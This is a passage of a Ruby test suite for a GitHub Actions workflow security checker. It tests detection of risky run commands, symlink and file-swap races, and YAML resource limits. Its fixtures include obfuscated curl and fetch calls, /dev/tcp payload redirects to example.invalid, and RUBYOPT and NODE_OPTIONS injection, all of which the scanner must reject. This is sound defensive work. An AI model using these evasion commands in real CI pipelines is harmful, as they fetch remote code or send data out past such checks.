      %q{interpreter=py; suffix=thon3; "$interpreter$suffix" scripts/download.py},
      %q{runner=node; flag=-e; "$runner" "$flag" 'fetch("https://example.invalid")'},
      %q{tool=awk; "$tool" 'BEGIN { system("curl https://example.invalid") }'},
      %q{runner=make; "$runner" -f scripts/unsafe.mk},
      %q{option=-c; git "$option" 'alias.fetch=!curl https://example.invalid' fetch},
      %q{subcommand=exec; pnpm "$subcommand" curl https://example.invalid/tool},
      %q{prefix=d; suffix=lx; pnpm "$prefix$suffix" malicious-package},
      %q{RUBYOPT=-rsocket ruby scripts/test-check-github-actions.rb},
      %q{env NODE_OPTIONS=--require=./scripts/unsafe.cjs node scripts/safe.mjs},
      %q{export RUBYOPT=-rsocket; ruby scripts/test-check-github-actions.rb},
      %q{command ruby scripts/test-check-github-actions.rb},
      %q{time pnpm test}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_bash_network_devices_as_redirect_targets
    commands = [
      %q{printf payload > /dev/tcp/example.invalid/443},
      %q{echo payload 3>/dev/udp/192.0.2.1/53},
      %q{exec 7<>/dev/tcp/example.invalid/80},
      %q{printf payload > "/dev/"tcp/example.invalid/443},
      %q{target=/dev/tcp/example.invalid/443; printf payload > "$target"},
      %q{printf payload | bash -c 'cat >/dev/tcp/example.invalid/443'}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_accepts_every_live_workflow_run_command
    commands = [
      %q{./scripts/check-github-actions.sh},
      %q{ruby scripts/test-check-github-actions.rb},
      %q{cargo fmt --all --check},
      %q{cargo clippy --workspace --all-targets -- -D warnings},
      %q{cargo xtask codegen --check},
      %q{cargo test --workspace},
      %q{pnpm install --frozen-lockfile --filter @anastro/web},
      %q{pnpm install --frozen-lockfile --filter @anastro/agents},
      %q{pnpm install --frozen-lockfile --filter "./sites/*"},
      %q{pnpm codegen && git diff --exit-code src/api/cluster.d.ts},
      %q{pnpm codegen && git diff --exit-code ../api/openapi/agents.json src/anastrod/cluster.d.ts},
      %q{pnpm typecheck},
      %q{pnpm test},
      %q{pnpm build},
      %q{pnpm --filter "./sites/*" check},
      %q{pnpm --filter "./sites/*" build}
    ]

    commands.each do |command|
      assert_empty scan_command(command), "expected live workflow command to pass: #{command.inspect}"
    end
  end

  def test_rejects_near_misses_of_approved_workflow_commands
    commands = [
      %q{ruby scripts/test-check-github-actions.rb --eval unsafe},
      %q{cargo test --workspace -- --ignored},
      %q{pnpm test -- --runInBand},
      %q{pnpm --filter "./sites/**" build},
      %q{git diff --exit-code .},
      %q{./scripts/check-github-actions.sh --unsafe},
      %Q{docker pull alpine@sha256:#{DIGEST} extra}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_ansi_c_quoting_but_detects_escaped_and_newline_concatenation
    assert_scan_error %q{$'curl' https://example.invalid/tool}, "cannot safely interpret run command"
    assert_scan_error %q{c\u\r\l https://example.invalid/tool}, "downloads a script or binary"
    assert_scan_error "c\\\n\"u\"rl https://example.invalid/tool", "downloads a script or binary"
    assert_scan_error "docker p\\\n\"u\"ll ubuntu:latest", "pulls a container image without an immutable sha256 digest"
  end

  def test_accepts_comments_and_ordinary_unrelated_commands
    commands = [
      %q{# curl https://example.invalid/tool},
      "printf ready # docker pull alpine:latest\n",
      %q{printf '%s\n' curl wget 'docker pull alpine:latest'},
      %q{echo curling wget2 dockerfile pull_request},
      %q{command -v curl},
      %q{command -V wget},
      %q{echo '# curl and docker pull are forbidden here'},
      %q{printf '%s\n' documentation/curl.md containers/docker-pull.md},
      %q{ruby scripts/test-check-github-actions.rb},
      %q{cargo clippy --workspace --all-targets -- -D warnings},
      %q{pnpm codegen && git diff --exit-code src/api/cluster.d.ts},
      %q{pnpm install --frozen-lockfile --filter "./sites/*"}
    ]

    commands.each do |command|
      assert_empty scan_command(command), "expected scanner to accept #{command.inspect}"
    end
  end

  def test_checks_literal_and_folded_yaml_run_scalars
    errors = check(<<~YAML)
      name: scalar styles
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - run: |
                "curl" \\
                  https://example.invalid/tool
            - run: >-
                docker "pull"
                alpine:latest
    YAML

    assert_equal 1, errors.count { |error| error.include?("downloads a script or binary") }
    assert_equal 1, errors.count { |error| error.include?("pulls a container image") }
  end

  def test_rejects_multiple_documents_and_invalid_yaml
    assert_error check("---\n#{base_workflow}\n---\n{}\n"), "exactly one YAML document"
    assert_error check("name: [\n"), "is not valid YAML"
  end

  def test_discovers_dot_prefixed_workflow_names
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/safe.yml", base_workflow)
      write_yaml(root, ".github/workflows/.evil.yml", <<~YAML)
        name: hidden
        on: pull_request_target
        permissions: { contents: write }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: actions/checkout@v4
      YAML
    end

    assert_error errors, ".github/workflows/.evil.yml uses pull_request_target"
    assert_error errors, ".github/workflows/.evil.yml:3 top-level permissions must contain only contents: read"
    assert_error errors, ".github/workflows/.evil.yml:8 action reference must be a full commit SHA"
  end

  def test_discovers_visible_yaml_and_yaml_in_hidden_directories
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/safe.yml", base_workflow)
      write_yaml(root, ".github/config.yml", "uses: actions/visible@v1\n")
      write_yaml(root, ".github/.hidden/config.yaml", "uses: actions/hidden@v2\n")
      write_yaml(root, ".github/.hidden/.nested/config.yml", "run: curl https://example.invalid/tool\n")
    end

    assert_error errors, ".github/config.yml:1 action reference must be a full commit SHA"
    assert_error errors, ".github/.hidden/config.yaml:1 action reference must be a full commit SHA"
    assert_error errors, ".github/.hidden/.nested/config.yml:1 downloads a script or binary"
  end

  def test_only_direct_children_of_workflows_are_workflow_files
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/.hidden/nested.yaml", "uses: actions/checkout@v4\n")
    end

    assert_error errors, ".github/workflows/.hidden/nested.yaml:1 action reference must be a full commit SHA"
    assert_error errors, ".github/workflows contains no workflow files"
    refute errors.any? { |error| error.include?("nested.yaml must declare top-level permissions") }
  end

  def test_rejects_symlinked_yaml_files_without_parsing_them
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/safe.yml", base_workflow)
      write_yaml(root, "outside.yaml", "uses: actions/checkout@v4\n")
      File.symlink(File.join(root, "outside.yaml"), File.join(root, ".github", "linked.yaml"))
    end

    assert_error errors, ".github/linked.yaml is a symlink; symlinks under .github are not allowed"
    refute errors.any? { |error| error.include?("linked.yaml:1 action reference") }
  end

  def test_rejects_symlinked_directories_without_traversing_them
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/safe.yml", base_workflow)
      write_yaml(root, "outside/hidden.yml", "uses: actions/checkout@v4\n")
      File.symlink(File.join(root, "outside"), File.join(root, ".github", ".linked"))
    end

    assert_error errors, ".github/.linked is a symlink; symlinks under .github are not allowed"
    refute errors.any? { |error| error.include?(".linked/hidden.yml") }
  end

  def test_reports_no_workflows_when_github_only_contains_other_yaml
    errors = check_tree do |root|
      write_yaml(root, ".github/config.yaml", "dependabot: configured\n")
    end

    assert_error errors, ".github/workflows contains no workflow files"
  end

  def test_keeps_yaml_extension_matching_case_sensitive
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/ignored.YML", "uses: actions/checkout@v4\n")
    end

    assert_equal [".github/workflows contains no workflow files"], errors
  end

  def test_accepts_unusual_workflow_filenames_without_skipping_them
    names = [
      "-leading-dash.yml",
      "space name.yaml",
      "unicode-工作-é.yml",
      "tab\tname.yaml",
      "line\nname.yml"
    ]

    errors = check_tree do |root|
      names.each { |name| write_yaml(root, File.join(".github/workflows", name), "uses: actions/checkout@v4\n") }
    end

    names.each do |name|
      assert_error errors, "#{File.join('.github/workflows', name)}:1 action reference must be a full commit SHA"
    end
  end

  def test_rejects_symlink_chains_without_following_them
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/safe.yml", base_workflow)
      target = File.join(root, "outside.yml")
      write_yaml(root, "outside.yml", "uses: actions/checkout@v4\n")
      second = File.join(root, ".github", "second.yml")
      File.symlink(target, second)
      File.symlink(second, File.join(root, ".github", "first.yml"))
    end

    assert_error errors, ".github/first.yml is a symlink"
    assert_error errors, ".github/second.yml is a symlink"
    refute errors.any? { |error| error.include?("first.yml:1 action reference") }
  end

  def test_rejects_github_replacement_between_lstat_and_descriptor_open
    Dir.mktmpdir("workflow-security-github-race") do |root|
      github = File.join(root, ".github")
      write_yaml(root, ".github/workflows/evil.yml", EVIL_WORKFLOW)
      replacement = File.join(root, "replacement")
      write_yaml(root, "replacement/workflows/safe.yml", base_workflow)

      errors, triggered = check_with_trace(root, :open_relative) do |event|
        next false unless event.binding.local_variable_get(:label) == ".github"

        File.rename(github, File.join(root, "original-github"))
        File.symlink(replacement, github)
        true
      end

      assert triggered
      assert_error errors, ".github is a symlink"
    end
  end

  def test_rejects_workflow_symlink_swap_between_lstat_and_descriptor_open
    Dir.mktmpdir("workflow-security-file-open-race") do |root|
      victim = File.join(root, ".github/workflows/victim.yml")
      safe = File.join(root, "safe.yml")
      write_yaml(root, "safe.yml", base_workflow)
      write_yaml(root, ".github/workflows/victim.yml", EVIL_WORKFLOW)

      errors, triggered = check_with_trace(root, :open_relative) do |event|
        next false unless event.binding.local_variable_get(:label) == ".github/workflows/victim.yml"

        File.rename(victim, File.join(root, "original.yml"))
        File.symlink(safe, victim)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/victim.yml is a symlink"
    end
  end

  def test_rejects_symlink_swap_after_read_when_opened_inode_is_unchanged
    Dir.mktmpdir("workflow-security-file-read-race") do |root|
      victim = File.join(root, ".github/workflows/victim.yml")
      safe = File.join(root, "safe.yml")
      write_yaml(root, "safe.yml", base_workflow)
      write_yaml(root, ".github/workflows/victim.yml", EVIL_WORKFLOW)

      errors, triggered = check_with_trace(root, :read_yaml_file) do |event|
        next false unless event.binding.local_variable_get(:path) == Pathname(victim)

        File.rename(victim, File.join(root, "original.yml"))
        File.symlink(safe, victim)
        keep_open_descriptor_fingerprint_stable(event)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/victim.yml is a symlink"
      assert_error errors, ".github/workflows/victim.yml changed while it was read"
    end
  end

  def test_rejects_file_swap_after_read_when_opened_inode_is_unchanged
    Dir.mktmpdir("workflow-security-file-swap") do |root|
      victim = File.join(root, ".github/workflows/victim.yml")
      safe = File.join(root, "safe.yml")
      write_yaml(root, "safe.yml", base_workflow)
      write_yaml(root, ".github/workflows/victim.yml", EVIL_WORKFLOW)

      errors, triggered = check_with_trace(root, :read_yaml_file) do |event|
        next false unless event.binding.local_variable_get(:path) == Pathname(victim)

        File.rename(victim, File.join(root, "original.yml"))
        File.rename(safe, victim)
        keep_open_descriptor_fingerprint_stable(event)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/victim.yml changed while it was read"
    end
  end

  def test_rejects_in_place_changes_during_file_read
    Dir.mktmpdir("workflow-security-file-change") do |root|
      victim = File.join(root, ".github/workflows/victim.yml")
      write_yaml(root, ".github/workflows/victim.yml", EVIL_WORKFLOW)

      errors, triggered = check_with_trace(root, :read_yaml_file) do |event|
        next false unless event.binding.local_variable_get(:path) == Pathname(victim)

        File.binwrite(victim, base_workflow)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/victim.yml changed while it was read"
    end
  end

  def test_walks_pinned_directory_when_workflows_is_replaced
    Dir.mktmpdir("workflow-security-directory-swap") do |root|
      workflows = File.join(root, ".github/workflows")
      replacement = File.join(root, "replacement-workflows")
      write_yaml(root, ".github/workflows/evil.yml", EVIL_WORKFLOW)
      write_yaml(root, "replacement-workflows/safe.yml", base_workflow)

      errors, triggered = check_with_trace(root, :walk_directory) do |event|
        next false unless event.binding.local_variable_get(:directory) == Pathname(workflows)

        File.rename(workflows, File.join(root, "original-workflows"))
        File.rename(replacement, workflows)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/evil.yml changed or disappeared during scan"
      assert_error errors, ".github/workflows changed or was replaced during scan"
    end
  end

  def test_rejects_file_type_change_between_classification_and_open
    Dir.mktmpdir("workflow-security-type-race") do |root|
      victim = File.join(root, ".github/workflows/victim.yml")
      write_yaml(root, ".github/workflows/victim.yml", EVIL_WORKFLOW)

      errors, triggered = check_with_trace(root, :open_relative) do |event|
        next false unless event.binding.local_variable_get(:label) == ".github/workflows/victim.yml"

        File.rename(victim, File.join(root, "original.yml"))
        Dir.mkdir(victim)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/victim.yml changed or was replaced while it was opened"
    end
  end

  def test_rejects_workflow_disappearance_after_discovery
    Dir.mktmpdir("workflow-security-disappearance") do |root|
      victim = File.join(root, ".github/workflows/victim.yml")
      write_yaml(root, ".github/workflows/victim.yml", EVIL_WORKFLOW)

      errors, triggered = check_with_trace(root, :parse) do |event|
        next false unless event.binding.local_variable_get(:path) == Pathname(victim)

        File.unlink(victim)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/victim.yml uses pull_request_target"
      assert_error errors, ".github/workflows/victim.yml changed or disappeared during scan"
    end
  end

  def test_directory_permission_errors_fail_closed
    Dir.mktmpdir("workflow-security-directory-permissions") do |root|
      locked_directory = File.join(root, ".github", "locked")
      write_yaml(root, ".github/workflows/safe.yml", base_workflow)
      write_yaml(root, ".github/locked/config.yml", "uses: actions/checkout@v4\n")
      File.chmod(0, locked_directory)

      assert_raises(Errno::EACCES) { WorkflowSecurityChecker.new(root).check }
    ensure
      File.chmod(0o700, locked_directory) if File.exist?(locked_directory)
    end
  end

  def test_file_permission_errors_fail_closed
    Dir.mktmpdir("workflow-security-file-permissions") do |root|
      locked_file = File.join(root, ".github/workflows/locked.yml")
      write_yaml(root, ".github/workflows/locked.yml", base_workflow)
      File.chmod(0, locked_file)

      assert_raises(Errno::EACCES) { WorkflowSecurityChecker.new(root).check }
    ensure
      File.chmod(0o600, locked_file) if File.exist?(locked_file)
    end
  end

  def test_accepts_an_ordinary_workflow_within_resource_limits
    assert_empty check(base_workflow)
  end

  def test_enforces_source_size_just_below_and_above_the_limit
    below = pad_source(base_workflow, WorkflowSecurityChecker::MAX_SOURCE_BYTES - 1)
    above = pad_source(base_workflow, WorkflowSecurityChecker::MAX_SOURCE_BYTES + 1)

    assert_empty check(below)
    assert_error check(above), "exceeds YAML source limit"
  end

  def test_enforces_scalar_size_just_below_and_above_the_limit
    below = workflow_with_scalar(WorkflowSecurityChecker::MAX_SCALAR_BYTES - 1)
    above = workflow_with_scalar(WorkflowSecurityChecker::MAX_SCALAR_BYTES + 1)

    assert_empty check(below)
    assert_error check(above), "scalar exceeds"
  end

  def test_enforces_node_count_just_below_and_above_the_limit
    below = workflow_with_node_count(WorkflowSecurityChecker::MAX_AST_NODES - 1)
    above = workflow_with_node_count(WorkflowSecurityChecker::MAX_AST_NODES + 1)

    assert_empty check(below)
    assert_error check(above), "AST exceeds"
  end

  def test_enforces_nesting_just_below_and_above_the_limit
    below = workflow_with_nesting(WorkflowSecurityChecker::MAX_NESTING - 1)
    above = workflow_with_nesting(WorkflowSecurityChecker::MAX_NESTING + 1)

    assert_empty check(below)
    assert_error check(above), "nesting exceeds"
  end

  def test_rejects_5000_nested_flow_mappings_without_exhausting_the_ruby_stack
    nested = "{ next: " * 4_999 + "{}" + " }" * 4_999

    assert_error check("#{base_workflow}nested: #{nested}\n"), "nesting exceeds"
  end

  def test_rejects_an_eight_mib_scalar_before_parsing
    scalar = "x" * (8 * 1024 * 1024)

    assert_error check("#{base_workflow}large: #{scalar}\n"), "exceeds YAML source limit"
  end

  def test_repository_check_accepts_a_clean_committed_checkout
    with_git_repository do |root|
      assert_empty RepositoryWorkflowSecurityChecker.new(root).check
    end
  end

  def test_repository_check_rejects_risky_worktree_with_safe_head_and_index
    with_git_repository do |root|
      write_yaml(root, ".github/workflows/fixture.yml", EVIL_WORKFLOW)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "worktree differs from the Git index under .github"
      assert_error errors, "uses pull_request_target"
    end
  end

  def test_repository_check_rejects_safe_worktree_with_risky_index
    with_git_repository do |root|
      write_yaml(root, ".github/workflows/fixture.yml", EVIL_WORKFLOW)
      git(root, "add", "--", ".github/workflows/fixture.yml")
      write_yaml(root, ".github/workflows/fixture.yml", base_workflow)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "Git index differs from HEAD under .github"
      assert_error errors, "worktree differs from the Git index under .github"
    end
  end

  def test_repository_check_reads_risky_head_after_attacker_rewrites_worktree_safe
    with_git_repository(workflow: EVIL_WORKFLOW) do |root|
      write_yaml(root, ".github/workflows/fixture.yml", base_workflow)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, ".github/workflows/fixture.yml uses pull_request_target"
      assert_error errors, "worktree differs from the Git index under .github"
    end
  end

  def test_repository_check_rejects_untracked_hidden_workflow_with_unusual_name
    with_git_repository do |root|
      write_yaml(root, ".github/workflows/.hidden\nname.yml", base_workflow)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "worktree contains untracked files under .github"
    end
  end

  def test_repository_check_rejects_deleted_workflow
    with_git_repository do |root|
      File.unlink(File.join(root, ".github/workflows/fixture.yml"))

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "worktree differs from the Git index under .github"
      assert_error errors, ".github/workflows contains no workflow files"
    end
  end

  def test_repository_check_rejects_committed_symlink
    with_git_repository do |root|
      write_yaml(root, "outside.yml", base_workflow)
      File.symlink("../../outside.yml", File.join(root, ".github/workflows/linked.yml"))
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, ".github/workflows/linked.yml\" has unsupported Git mode 120000"
      assert_error errors, ".github/workflows/linked.yml is a symlink"
    end
  end

  def test_repository_check_rejects_committed_gitlink
    with_git_repository do |root|
      head = git(root, "rev-parse", "HEAD").strip
      git(root, "update-index", "--add", "--cacheinfo", "160000,#{head},.github/vendor")
      git(root, "commit", "--quiet", "-m", "add gitlink")

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, ".github/vendor\" has unsupported Git mode 160000 and type commit"
    end
  end

  def test_repository_check_rejects_sparse_checkout
    with_git_repository do |root|
      git(root, "config", "core.sparseCheckout", "true")

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "sparse checkout is not supported"
    end
  end

  def test_repository_check_ignores_alternate_index_environment
    with_git_repository do |root|
      alternate_index = File.join(root, "safe-index")
      FileUtils.cp(File.join(root, ".git/index"), alternate_index)
      write_yaml(root, ".github/workflows/fixture.yml", EVIL_WORKFLOW)
      git(root, "add", "--", ".github/workflows/fixture.yml")
      write_yaml(root, ".github/workflows/fixture.yml", base_workflow)

      original_index = ENV["GIT_INDEX_FILE"]
      ENV["GIT_INDEX_FILE"] = alternate_index
      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "Git index differs from HEAD under .github"
    ensure
      ENV["GIT_INDEX_FILE"] = original_index
    end
  end

  def test_repository_check_rejects_repository_root_replacement
    with_git_repository do |root|
      moved = "#{root}-moved"
      checker = RepositoryWorkflowSecurityChecker.new(root)
      trace = TracePoint.new(:call) do |event|
        next unless event.defined_class == RepositoryWorkflowSecurityChecker
        next unless event.method_id == :committed_yaml_sources

        trace.disable
        File.rename(root, moved)
        Dir.mkdir(root)
      end

      errors = trace.enable { checker.check }

      assert_error errors, "repository root changed or was replaced"
    ensure
      trace&.disable
      FileUtils.rm_rf(root) if File.exist?(root)
      File.rename(moved, root) if moved && File.exist?(moved)
    end
  end

  def test_ci_runs_immutable_workflow_check_before_pr_controlled_tests
    ci = File.read(File.join(__dir__, "..", ".github/workflows/ci.yml"))
    workflow_security = ci[/^  workflow-security:\n(.*?)(?=^  [a-zA-Z0-9_-]+:|\z)/m, 1]
    refute_nil workflow_security

    run_steps = workflow_security.scan(/^      - run: (.+)$/).flatten
    assert_equal "./scripts/check-github-actions.sh", run_steps.first
    assert_equal "ruby scripts/test-check-github-actions.rb", run_steps.fetch(1)
  end

  private

  def base_workflow(on: "push", permissions: "{ contents: read }")
    <<~YAML
      name: fixture
      on: #{on}
      permissions: #{permissions}
      jobs: {}
    YAML
  end

  def check(workflow)
    check_tree { |root| write_yaml(root, ".github/workflows/fixture.yml", workflow) }
  end

  def check_tree
    Dir.mktmpdir("workflow-security-test") do |root|
      yield root
      return WorkflowSecurityChecker.new(root).check
    end
  end

  def with_git_repository(workflow: base_workflow)
    Dir.mktmpdir("workflow-security-repository") do |root|
      git(root, "init", "--quiet")
      write_yaml(root, ".github/workflows/fixture.yml", workflow)
      git_commit(root)
      yield root
    end
  end

  def git_commit(root)
    git(root, "add", "--all")
    git(root, "commit", "--quiet", "-m", "fixture")
  end

  def git(root, *arguments)
    stdout, stderr, status = Open3.capture3(
      { "LC_ALL" => "C", "PATH" => "/usr/bin:/bin" },
      RepositoryWorkflowSecurityChecker::GIT,
      "-C", root,
      "-c", "core.hooksPath=/dev/null",
      "-c", "user.name=Workflow Security Test",
      "-c", "user.email=workflow-security@example.invalid",
      *arguments,
      unsetenv_others: true,
      binmode: true
    )
    raise "git #{arguments.join(' ')} failed: #{stderr}" unless status.success?

    stdout
  end

  def check_with_trace(root, method_name)
    triggered = false
    trace = nil
    trace = TracePoint.new(:call) do |event|
      next unless event.defined_class == WorkflowSecurityChecker && event.method_id == method_name
      next if triggered

      trace.disable { triggered = yield event }
    end

    errors = trace.enable { WorkflowSecurityChecker.new(root).check }
    [errors, triggered]
  ensure
    trace&.disable
  end

  # Linux filesystems need not update an opened inode's fingerprint when its
  # directory entry is renamed. Model that behavior on every test platform.
  def keep_open_descriptor_fingerprint_stable(event)
    io = event.binding.local_variable_get(:io)
    opened = event.binding.local_variable_get(:opened)
    io.define_singleton_method(:stat) { opened }
  end

  def write_yaml(root, relative_path, contents)
    path = File.join(root, relative_path)
    FileUtils.mkdir_p(File.dirname(path))
    File.write(path, contents)
  end
  def pad_source(workflow, bytes)
    padding = bytes - workflow.bytesize
    raise "fixture is too large" if padding < 2

    workflow + "#" + ("x" * (padding - 2)) + "\n"
  end

  def workflow_with_scalar(bytes)
    "#{base_workflow}metadata: #{"x" * bytes}\n"
  end

  def workflow_with_node_count(target)
    prefix = "#{base_workflow}many: ["
    baseline = ast_node_count("#{prefix}]\n")
    source = "#{prefix}#{(["null"] * (target - baseline)).join(",")}]\n"
    raise "node fixture has #{ast_node_count(source)} nodes, expected #{target}" unless ast_node_count(source) == target

    source
  end

  def workflow_with_nesting(target)
    # The workflow root is the first collection; the nested sequence supplies the rest.
    sequence_depth = target - 1
    "#{base_workflow}nested: #{"[" * sequence_depth}null#{"]" * sequence_depth}\n"
  end

  def ast_node_count(source)
    count = 0
    stack = [Psych.parse_stream(source)]
    until stack.empty?
      node = stack.pop
      count += 1
      children = node.respond_to?(:children) ? node.children : nil
      children.each { |child| stack << child } if children
    end
    count
  end

  def scan_command(command)
    RunCommandScanner.new(WorkflowSecurityChecker::SHA_256_IMAGE).scan(command)
  end

  def assert_scan_error(command, message)
    errors = scan_command(command)
    assert errors.any? { |error| error.include?(message) }, "expected #{message.inspect} for #{command.inspect}, got:\n#{errors.join("\n")}"
  end

  def assert_error(errors, message)
    assert errors.any? { |error| error.include?(message) }, "expected #{message.inspect} in:\n#{errors.join("\n")}"
  end
end
